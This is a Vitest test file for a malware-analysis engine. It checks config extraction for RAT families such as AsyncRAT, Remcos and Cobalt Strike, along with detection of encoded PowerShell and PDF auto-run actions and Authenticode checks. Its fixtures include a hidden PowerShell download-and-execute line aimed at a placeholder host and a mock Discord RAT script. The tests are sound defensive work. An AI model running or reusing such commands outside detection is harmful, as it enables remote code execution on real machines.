import { beforeAll, describe, expect, it } from 'vitest'
import { existsSync, readFileSync } from 'node:fs'
import { join } from 'node:path'
import SevenZip from '7z-wasm'
import { analyze } from '../src/engine/pipeline'
import { judge } from '../src/shared/verdict'
import { useRoots } from '../src/engine/formats/authenticode'
import { rc4 } from '../src/engine/config/crypto'
import { remcos } from '../src/engine/config/native'
import { identify } from '../src/engine/formats/filetype'
import { vbaDecompress } from '../src/engine/formats/ole'
import type { AnalysisEvent, ConfigBlock, ConfigField, Report } from '../src/shared/types'
import type { Pe } from '../src/engine/formats/pe'
import * as fx from './fixtures'
import { windowsRoots } from '../src/main/roots'

const rules = readFileSync(join(__dirname, '../rules/families.yar'), 'utf8')
async function run(path: string, passwords = ['', 'infected'], events: AnalysisEvent[] = []) { const r = await analyze({ id: 't', path, rules, passwords }, (e) => events.push(e)); return { ...r, ...judge(r) } as Report }
const val = (b: ConfigBlock | undefined, k: string) => b?.fields.find((f) => f.key === k)?.value
const list = (f: unknown) => (f as ConfigField[]).map((x) => x.value)

describe.runIf(fx.canCompile)('.NET configurations', () => {
  it('AsyncRAT: decrypts every field after HMAC verification', async () => {
    const r = await run(fx.asyncRat()), c = r.configs[0]
    expect(c.family).toBe('AsyncRAT'); expect(r.verdict).toBe('malicious')
    expect(val(c, 'Hosts')).toBe('c2.example-fixture.net,198.51.100.7')
    expect(list(val(c, 'C2 endpoints'))).toEqual(['c2.example-fixture.net:6606', 'c2.example-fixture.net:7707', '198.51.100.7:6606', '198.51.100.7:7707'])
    expect(val(c, 'MTX')).toBe('AsyncMutex_fixture'); expect(val(c, 'InstallFile')).toBe('svc.exe')
    expect(c.fields.find((f) => f.key === 'NeverSet')).toMatchObject({ value: null, state: 'unrecovered' })
    expect(r.network.some((n) => n.fromConfig && n.value.startsWith('198.51.100.7'))).toBe(true)
  })
  it('fork with its own salt: recovers the salt from field data', async () => { const c = (await run(fx.customSalt())).configs[0]; expect(val(c, 'Hosts')).toBe('fork.example-fixture.net'); expect(val(c, 'MTX')).toBe('ForkMutex') })
  it('Quasar 1.3: AES-128 variant', async () => { const c = (await run(fx.quasar13())).configs[0]; expect(c.family).toBe('Quasar RAT'); expect(val(c, 'HOSTS')).toBe('q.example-fixture.net:4782;'); expect(val(c, 'INSTALL')).toBe(true); expect(val(c, 'RECONNECTDELAY')).toBe(3000); expect(list(val(c, 'C2 endpoints'))).toEqual(['q.example-fixture.net:4782']) })
  it('XWorm: address, port and password', async () => { const r = await run(fx.xworm()), c = r.configs[0]; expect(c.family).toBe('XWorm'); expect(val(c, 'Hosts')).toBe('x.example-fixture.net'); expect(val(c, 'Port')).toBe('7000'); expect(val(c, 'KEY')).toBe('<123456789>'); expect(val(c, 'Sleep')).toBe(3); expect(r.family).toBe('XWorm') })
  it('njRAT: Base64 victim name', async () => { const c = (await run(fx.njrat())).configs[0]; expect(c.family).toBe('njRAT'); expect(val(c, 'VN')).toBe('HacKed_fixture'); expect(list(val(c, 'C2 endpoints'))).toEqual(['n.example-fixture.net:5552']) })
  it('Discord RAT: full token, server ID and derived bot ID', async () => { const r = await run(fx.discordRat()), c = r.configs[0]; expect(c.family).toBe('Discord RAT'); expect(val(c, 'Bottoken')).toBe(fx.FAKE_TOKEN); expect(val(c, 'Guildid')).toBe(fx.GUILD); expect(val(c, 'Bottoken → bot user ID')).toBe('1098765432109876543') })
  it('finds a sample inside a password protected 7z', async () => {
    const z = await SevenZip({ print: () => {} }); z.FS.writeFile('inner.exe', fx.read(fx.xworm())); z.callMain(['a', '-mhe=on', '-pinfected', 'o.7z', 'inner.exe'])
    const p = fx.put('locked.7z', Buffer.from(z.FS.readFile('o.7z') as Uint8Array))
    const r = await run(p); expect(r.configs[0]).toMatchObject({ family: 'XWorm', source: 'inner.exe' }); expect(r.needsPassword).toBe(false)
    const l = await run(p, ['', 'nope']); expect(l.needsPassword).toBe(true); expect(l.configs).toEqual([])
  })
})

describe('native configurations', () => {
  it('Remcos: RC4 settings resource', () => {
    const key = Buffer.from('0102030405060708', 'hex'), sep = '|\x1e\x1e\x1f|'
    const parts = Array.from({ length: 55 }, () => ''); parts[0] = 'r.example-fixture.net:2404:pass1\x1er2.example-fixture.net:2405:0'; parts[1] = 'RemoteHost'; parts[3] = '\x01'; parts[14] = 'Rmc-FIXTURE'
    const res = Buffer.concat([Buffer.from([key.length]), key, rc4(key, Buffer.from(parts.join(sep), 'latin1'))])
    const c = remcos(res, { resources: [{ type: 'RCDATA', name: 'SETTINGS', lang: 0, offset: 0, size: res.length }] } as unknown as Pe)
    expect(list(val(c, 'C2 endpoints'))).toEqual(['r.example-fixture.net:2404', 'r2.example-fixture.net:2405']); expect(val(c, 'Mutex')).toBe('Rmc-FIXTURE'); expect(val(c, 'Install flag')).toBe(true); expect(list(val(c, 'Hosts:Port:Password [0]'))).toEqual(['r.example-fixture.net', '2404', 'pass1'])
  })
  it('Cobalt Strike: XORed settings table', async () => { const c = (await run(fx.put('beacon.bin', fx.beaconBlob()))).configs[0]; expect(c.family).toBe('Cobalt Strike'); expect(val(c, 'SleepTime')).toBe(60000); expect(list(val(c, 'C2 endpoints'))).toEqual(['cs.example-fixture.net:443']); expect(val(c, 'Watermark')).toBe(987654321) })
  it('PyInstaller: assignments from bytecode, 64-bit IDs intact', async () => {
    const pe = existsSync('C:/Windows/System32/where.exe') ? fx.read('C:/Windows/System32/where.exe') : null; if (!pe) return
    const r = await run(fx.put('bundle.exe', Buffer.concat([pe, fx.pyInstallerBlob()]))), c = r.configs[0]
    expect(c.family).toBe('Discord RAT'); expect(val(c, 'TOKEN')).toBe(fx.FAKE_TOKEN); expect(val(c, 'GUILD_ID')).toBe(fx.GUILD); expect(val(c, 'WEBHOOK_URL')).toBe(fx.FAKE_HOOK)
  })
})

describe('scripts', () => {
  it('Python bot: keeps values and names', async () => {
    const r = await run(fx.put('bot.py', `import discord, subprocess\nfrom PIL import ImageGrab\nTOKEN = "${fx.FAKE_TOKEN}"\nGUILD_ID = ${fx.GUILD}\nCHANNEL_ID = 1012345678901234999\nWEBHOOK = '${fx.FAKE_HOOK}'\nbot = commands.Bot(command_prefix="!")\nbot.run(TOKEN)\n`)), c = r.configs[0]
    expect(c.family).toBe('Discord RAT'); expect(val(c, 'TOKEN')).toBe(fx.FAKE_TOKEN); expect(val(c, 'GUILD_ID')).toBe(fx.GUILD); expect(val(c, 'CHANNEL_ID')).toBe('1012345678901234999')
  })
  it('PowerShell: peels an encoded command', async () => {
    const inner = "$c2 = 'ps.example-fixture.net'; IEX (New-Object Net.WebClient).DownloadString('http://ps.example-fixture.net/a')"
    const r = await run(fx.put('run.ps1', `powershell -w hidden -enc ${Buffer.from(inner, 'utf16le').toString('base64')}`))
    expect(r.findings.map((f) => f.title)).toContain('Encoded PowerShell command'); expect(r.network.map((n) => n.value)).toContain('http://ps.example-fixture.net/a'); expect(r.verdict).toBe('suspicious')
  })
  it('batch variables', async () => { const r = await run(fx.put('x.bat', '@echo off\r\nset "SERVER_IP=203.0.113.9"\r\nset PORT=4444\r\n')); expect(val(r.configs[0], 'SERVER_IP')).toBe('203.0.113.9') })
  it('plain text stays unknown and empty of claims', async () => { const r = await run(fx.put('note.txt', 'Shopping list\nmilk, eggs and bread\n')); expect(r.verdict).toBe('unknown'); expect(r.configs).toEqual([]); expect(r.findings).toEqual([]) })
})

describe('formats', () => {
  it('PDF with an auto-run action', async () => { const r = await run(fx.put('a.pdf', '%PDF-1.7\n1 0 obj\n<< /Type /Catalog /OpenAction << /S /J#61vaScript /JS (app.alert(1)) >> >>\nendobj\n')); expect(r.findings[0]).toMatchObject({ id: 'pdf.js', severity: 'high' }) })
  it('VBA decompression, MS-OVBA 3.2.1 example', () => { const b = Buffer.from('0119b000616263646566676800696a6b6c6d6e6f700071727374757610787977 7a2e'.replace(/ /g, ''), 'hex'); b.writeUInt16LE(0xb000 | (b.length - 1 - 3), 1); expect(vbaDecompress(b).toString('latin1').startsWith('abcdefghijklmnopqrstuv')).toBe(true) })
  it('survives truncated and hostile input', async () => {
    const pe = existsSync(fx.CSC) ? fx.read(fx.CSC) : Buffer.from('MZ')
    for (let i = 0; i < 25; i++) { const b = Buffer.from(pe.subarray(0, 4000 + i * 2500)); for (let k = 0; k < 40; k++) b[(k * 7919 + i * 104729) % Math.min(b.length, 1500) + 64] = (k * i * 31) & 255; const r = await run(fx.put('mangled.exe', b)); expect(r.hashes.sha256).toHaveLength(64) }
  }, 120000)
  it('identifies by content, not by name', () => { expect(identify(Buffer.from('Rar!\x1a\x07\x01\x00', 'latin1'), 'x.txt').name).toBe('RAR archive') })
  it('rejects an empty file', async () => { await expect(run(fx.put('empty.bin', ''))).rejects.toThrow('empty') })
})

describe.runIf(process.platform === 'win32')('Authenticode', () => {
  const exe = join(__dirname, '../node_modules/electron/dist/electron.exe')
  const signed = [process.execPath, 'C:/Program Files (x86)/Microsoft/Edge/Application/msedge.exe'].filter(existsSync)
  beforeAll(async () => useRoots(await windowsRoots()), 30000)
  it('trusts Microsoft roots that a fresh Windows has not installed yet', async () => {
    useRoots([]); const r = await run(process.execPath); useRoots(await windowsRoots())
    if (r.signature.certificates.some((c) => c.subject.startsWith('Microsoft Identity Verification Root'))) expect(r.signature.status).toBe('valid')
  }, 60000)
  it('verifies a genuine signature and catches tampering', async () => {
    const r = await run(signed[0]); expect(r.signature.status, `${r.signature.summary}: ${r.signature.certificates.map((c) => `${c.subject} < ${c.issuer}`).join(' | ')}`).toBe('valid'); expect(r.verdict).toBe('unknown')
    const b = Buffer.from(fx.read(signed.at(-1)!)); b[0x2000] ^= 1; const t = await run(fx.put('tampered.exe', b)); expect(t.signature).toMatchObject({ status: 'invalid', summary: 'File was modified after signing' })
  }, 120000)
  it('reports unsigned files as unsigned', async () => { if (existsSync(exe)) expect((await run(exe)).signature.status).toBe('unsigned') }, 120000)
})
